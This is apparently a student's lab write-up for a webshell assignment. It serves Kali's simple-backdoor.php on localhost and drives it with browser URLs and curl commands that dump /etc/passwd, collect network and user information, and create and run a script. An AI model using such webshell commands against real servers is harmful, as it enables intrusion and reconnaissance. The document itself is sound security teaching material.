# Assignment 7.1 WebShells

### Preparation
Stuff I Did
```
mkdir week7
cd week7
```
* On Kali, create a directory for this purpose called webshell.  In this directory
```
mkdir webshell
cd webshell
```
  * create a file with html content called index.html. 
```
touch index.html
ls
```
  * copy /usr/share/webshells/php/simple-backdoor.php to the directory
// In cp command dot refers to current directory
```
cp /usr/share/webshells/php/simple-backdoor.php .
ls
```
### PHP Web Server
* Just as we did with python's HTTP.Server Module, we can invoke a simple web server with  PHP.  Here's the syntax.  If you are using a high port (>1024) you don't need to be root.  Let's do that instead of having a root invoked webshell on our box.  Make sure you are listening on 127.0.0.1 and not 0.0.0.0 or your actual IP address.   By listening on 127.0.0.1, we are not exposing our webshell to remote parties.
```
php -S 127.0.0.1:8090 -t .
```
* Open another terminal and examine the contents of your php file.  This extraordinarily simple file has been a tool used in many exploits. Note that the Get Request Parameter 'cmd' contains the string to be executed. To use it properly, spaces need to be replaced with '+'.  Not all webshells have this issue.
  * Open another terminal
```
cd /week7/webshell
cat simple-backdoor.php
```
<img width="555" alt="Deliverable 0" src="https://user-images.githubusercontent.com/60114072/196465223-3deeea0e-8366-454b-a1c1-cae27dbcffc6.png">

* Experiment with this or other webshells you find.

### Deliverable 1:  Provide a screenshot of your own /etc/passwd dump similar to the one below
* Open chrome,  type. the following into the search bar
```
127.0.0.1:8090/simple-backdoor.php?cmd=cat+/etc/passwd
```
<img width="934" alt="Deliverable 1" src="https://user-images.githubusercontent.com/60114072/196465283-aa5bda20-675e-465e-a904-b637c950da90.png">

### Deliverable 2.  Figure out how to do the same thing without the web browser using curl at the kali terminal. Provide a screenshot similar to the one below.
```
curl 127.0.0.1:8090/simple-backdoor.php?cmd=cat+/etc/passwd
```
<img width="735" alt="Deliverable 2" src="https://user-images.githubusercontent.com/60114072/196466458-82949c95-f856-485f-9866-fc61c0134bd9.png">

### Deliverable 3.  Continuing your use of curl or your webbrowser and webshell, get/do the following:
* IP Address Information
```
curl 127.0.0.1:8090/simple-backdoor.php?cmd=hostname+-I
or
curl 127.0.0.1:8090/simple-backdoor.php?cmd=ifconfig
```
<img width="562" alt="Deliverable 3a1 (IP Addr Info)" src="https://user-images.githubusercontent.com/60114072/196471234-49d5ecc2-214b-421f-87ec-8302ad706a8b.png">
<img width="740" alt="Deliverable 3a2 (IP Addr Info)" src="https://user-images.githubusercontent.com/60114072/196471235-3d5b45fc-ba34-4313-b599-24d9915ece01.png">

* Current User
```
curl 127.0.0.1:8090/simple-backdoor.php?cmd=whoami
```
<img width="505" alt="Deliverable 3b" src="https://user-images.githubusercontent.com/60114072/196471262-aef9aa94-8136-4125-a5a9-7c4ca59dc524.png">

* Try using your webshell and echo to create a script.sh file that has an arbitrary command in it.
* change script.sh to executable
* Run your script.sh file
```
echo "pwd" > myscript.sh
chmod 777 myscript.sh
./myscript.sh
```
<img width="337" alt="Deliverable3c" src="https://user-images.githubusercontent.com/60114072/196471280-63f69b08-9316-44f6-bb2d-22401ec6f7b6.png">

//you can use ls to check that the script was made
Provide screenshots that show the url used (either curl and terminal or the browser as well as the output.



